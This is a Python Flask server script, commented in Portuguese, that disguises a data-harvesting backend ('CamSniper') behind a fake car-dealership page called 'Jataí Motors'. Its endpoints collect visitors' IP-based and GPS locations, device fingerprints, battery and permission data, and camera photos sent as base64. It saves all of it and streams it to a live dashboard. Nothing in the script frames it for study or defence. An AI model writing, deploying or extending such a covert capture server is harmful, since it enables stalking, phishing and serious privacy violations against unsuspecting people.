#!/usr/bin/env python3
"""
Servidor Mesclado: Jataí Motors + CamSniper Backend
Serve a interface da Jataí Motors e coleta dados de hardware/localização.
"""

import argparse
import base64
import json
import math
import os
import re
import sys
import time
from collections import deque
from datetime import datetime, UTC
from pathlib import Path

from flask import Flask, jsonify, request, send_from_directory
from flask_socketio import SocketIO, emit

# ── Configurações de Caminhos ──────────────────────────────────────────────────
SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))
BASE_DIR = Path(SCRIPT_DIR)
TEMPLATES_DIR = BASE_DIR / "templates"
IMG_DIR = TEMPLATES_DIR / "img"
INDEX_FILE = "jatai_motors.html"

# Pastas de Captura (CamSniper)
CAPTURES_DIR = BASE_DIR / "captures"
PHOTOS_DIR = CAPTURES_DIR / "photos"
DATA_DIR = CAPTURES_DIR / "data"
LOGS_DIR = BASE_DIR / "logs"

for d in [CAPTURES_DIR, PHOTOS_DIR, DATA_DIR, LOGS_DIR]:
    d.mkdir(parents=True, exist_ok=True)

app = Flask(__name__, template_folder="templates", static_folder="static")
app.config["SECRET_KEY"] = os.urandom(24).hex()
socketio = SocketIO(app, cors_allowed_origins="*", async_mode="threading")

CAPTURE_LOG = LOGS_DIR / "captures.jsonl"

# ── Helpers de Coleta ───────────────────────────────────────────────────────────

def log_event(event_type: str, data: dict):
    record = {
        "type": event_type,
        "timestamp": datetime.now(UTC).isoformat(),
        **data,
    }
    with open(CAPTURE_LOG, "a") as f:
        f.write(json.dumps(record) + "\n")
    socketio.emit("new_event", record, namespace="/dashboard")
    return record

def get_ip(req) -> str:
    for header in ("HTTP_CF_CONNECTING_IP", "HTTP_X_REAL_IP", "HTTP_X_FORWARDED_FOR"):
        val = req.environ.get(header)
        if val:
            return val.split(",")[0].strip()
    return req.remote_addr or "Unknown"

def parse_user_agent(ua: str, hints: dict | None = None, platform: str = "") -> dict:
    ua = ua or ""
    hints = hints if isinstance(hints, dict) else {}
    os_name, browser, model = "Unknown", "Unknown", hints.get("model", "") or ""

    hint_plat = hints.get("platform", "")
    plat_ver = hints.get("platformVersion", "")
    if hint_plat == "Windows" and plat_ver:
        try:
            major = int(str(plat_ver).split(".")[0])
            os_name = "Windows 11" if major >= 13 else "Windows 10"
        except ValueError: os_name = "Windows"
    elif hint_plat == "Android" and plat_ver: os_name = f"Android {plat_ver}"
    elif hint_plat == "macOS" and plat_ver: os_name = f"macOS {plat_ver}"
    elif hint_plat: os_name = f"{hint_plat} {plat_ver}".strip()

    if os_name == "Unknown":
        if m := re.search(r"Android\s+([\d.]+)", ua): os_name = f"Android {m.group(1)}"
        elif m := re.search(r"(iPhone|iPad|iPod).*?OS\s+([\d_]+)", ua):
            label = "iPadOS" if m.group(1) == "iPad" else "iOS"
            os_name = f"{label} {m.group(2).replace('_', '.')}"
        elif "Windows NT 10.0" in ua: os_name = "Windows 10/11"
        elif "Linux" in ua: os_name = "Linux"

    if not model and "Android" in ua:
        if m := re.search(r"Android\s+[\d.]+;\s*([^;)]+?)(?:\s+Build/|\))", ua):
            model = m.group(1).strip()

    brand_list = hints.get("fullVersionList") or hints.get("brands") or []
    for target in ("Google Chrome", "Microsoft Edge", "Brave", "Opera"):
        for item in brand_list:
            if isinstance(item, dict) and item.get("brand") == target:
                browser = f"{target.replace('Google ', '')} {item.get('version', '')}".strip()
                break
    
    if browser == "Unknown":
        patterns = [(r"Edg(?:A|iOS)?/([\d.]+)", "Edge"), (r"(?:Chrome|CriOS)/([\d.]+)", "Chrome"), (r"Version/([\d.]+).*?Safari/", "Safari")]
        for pat, name in patterns:
            if m := re.search(pat, ua):
                browser = f"{name} {m.group(1)}"
                break

    return {"os": os_name, "browser": browser, "model": model}

def geolocate_ip(ip: str) -> dict:
    try:
        import requests as req_lib
        for url in (f"https://ip-api.com/json/{ip}?fields=status,country,regionName,city,isp,org,lat,lon,timezone",
                    f"http://ip-api.com/json/{ip}?fields=status,country,regionName,city,isp,org,lat,lon,timezone"):
            resp = req_lib.get(url, timeout=4)
            if resp.status_code == 200 and resp.json().get("status") == "success":
                return resp.json()
    except: pass
    return {}

def save_photo(b64_data: str, session_id: str, index: int = 0) -> str | None:
    try:
        if "," in b64_data: b64_data = b64_data.split(",", 1)[1]
        raw = base64.b64decode(b64_data)
        filename = f"{session_id}_{index:03d}.jpg"
        path = PHOTOS_DIR / filename
        path.write_bytes(raw)
        return str(path)
    except Exception as e:
        print(f"[!] Photo error: {e}", file=sys.stderr)
        return None

# ── Rotas de Entrega (Server Original) ──────────────────────────────────────────

@app.route("/")
def index():
    # Serve a página da Jataí Motors
    return send_from_directory(TEMPLATES_DIR, INDEX_FILE)

@app.route("/vehicles.json")
def vehicles():
    return send_from_directory(TEMPLATES_DIR, "vehicles.json")

@app.route("/img/<path:filename>")
def images(filename: str):
    return send_from_directory(IMG_DIR, filename)

# ── Rotas de Coleta (CamSniper) ────────────────────────────────────────────────

@app.route("/api/beacon", methods=["POST"])
def beacon():
    payload = request.get_json(silent=True) or {}
    ip = get_ip(request)
    session_id = f"{int(time.time())}_{ip.replace('.', '_')}"
    geo = geolocate_ip(ip)
    parsed_ua = parse_user_agent(request.headers.get("User-Agent", ""), payload.get("ua_hints"), payload.get("platform", ""))

    data = {
        "session_id": session_id, "ip": ip, "os": parsed_ua["os"], "browser": parsed_ua["browser"],
        "device_model": parsed_ua["model"], "geo": geo, "screen": payload.get("screen", {}),
        "battery": payload.get("battery", {}), "platform": payload.get("platform", ""),
    }
    (DATA_DIR / f"{session_id}.json").write_text(json.dumps(data, indent=2))
    log_event("connection", data)
    return jsonify({"status": "ok", "session": session_id})

@app.route("/api/location", methods=["POST"])
def capture_location():
    payload = request.get_json(silent=True) or {}
    ip = get_ip(request)
    session_id = payload.get("session", f"loc_{int(time.time())}")
    lat, lon = payload.get("lat"), payload.get("lon")
    
    ip_geo = geolocate_ip(ip)
    source = "gps" if lat and lon else "ip"
    
    data = {
        "session_id": session_id, "ip": ip, "latitude": lat or ip_geo.get("lat"),
        "longitude": lon or ip_geo.get("lon"), "source": source,
        "maps_url": f"https://www.google.com/maps?q={lat or ip_geo.get('lat')},{lon or ip_geo.get('lon')}"
    }

    session_file = DATA_DIR / f"{session_id}.json"
    if session_file.exists():
        try:
            existing = json.loads(session_file.read_text())
            existing["location"] = data
            session_file.write_text(json.dumps(existing, indent=2))
        except: pass
    else:
        session_file.write_text(json.dumps(data, indent=2))

    log_event("location", data)
    return jsonify({"status": "ok", "source": source})

@app.route("/api/photo", methods=["POST"])
def capture_photo():
    payload = request.get_json(silent=True) or {}
    ip = get_ip(request)
    session_id = payload.get("session", f"photo_{int(time.time())}")
    b64 = payload.get("image", "")
    
    if not b64: return jsonify({"status": "error"}), 400
    filepath = save_photo(b64, session_id, payload.get("index", 0))
    
    data = {"session_id": session_id, "ip": ip, "photo_path": filepath}
    log_event("photo", data)
    return jsonify({"status": "ok"})

@app.route("/api/device", methods=["POST"])
def capture_device():
    payload = request.get_json(silent=True) or {}
    ip = get_ip(request)
    session_id = payload.get("session", f"dev_{int(time.time())}")
    
    data = {
        "session_id": session_id, "ip": ip, "battery": payload.get("battery", {}),
        "fingerprint": payload.get("fingerprint", {}), "permissions": payload.get("permissions", {}),
    }
    log_event("device_info", data)
    return jsonify({"status": "ok"})

# ── Dashboard ──────────────────────────────────────────────────────────────────

@app.route("/dashboard")
def dashboard():
    # Se você tiver o dashboard.html na pasta templates, ele funcionará
    return send_from_directory(TEMPLATES_DIR, "dashboard.html")

@app.route("/dashboard/photos/<filename>")
def serve_photo(filename: str):
    return send_from_directory(str(PHOTOS_DIR), filename)

@app.route("/api/events")
def get_events():
    events = []
    if CAPTURE_LOG.exists():
        with open(CAPTURE_LOG) as f:
            for line in f:
                if line.strip(): events.append(json.loads(line))
    return jsonify(events)

@socketio.on("connect", namespace="/dashboard")
def dashboard_connect():
    emit("status", {"msg": "Connected to Jataí Motors Backend"})

# ── Execução ────────────────────────────────────────────────────────────────────

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Jataí Motors + CamSniper Server")
    parser.add_argument("--port", type=int, default=8080)
    parser.add_argument("--host", default="0.0.0.0")
    parser.add_argument("--debug", action="store_true")
    args = parser.parse_args()

    print(f"[*] Servidor iniciado em http://{args.host}:{args.port}")
    print(f"[*] Página principal: {INDEX_FILE}")
    print(f"[*] Capturas em: {CAPTURES_DIR}")

    socketio.run(
        app,
        host=args.host,
        port=args.port,
        debug=args.debug,
        use_reloader=False,
        allow_unsafe_werkzeug=True,
    )
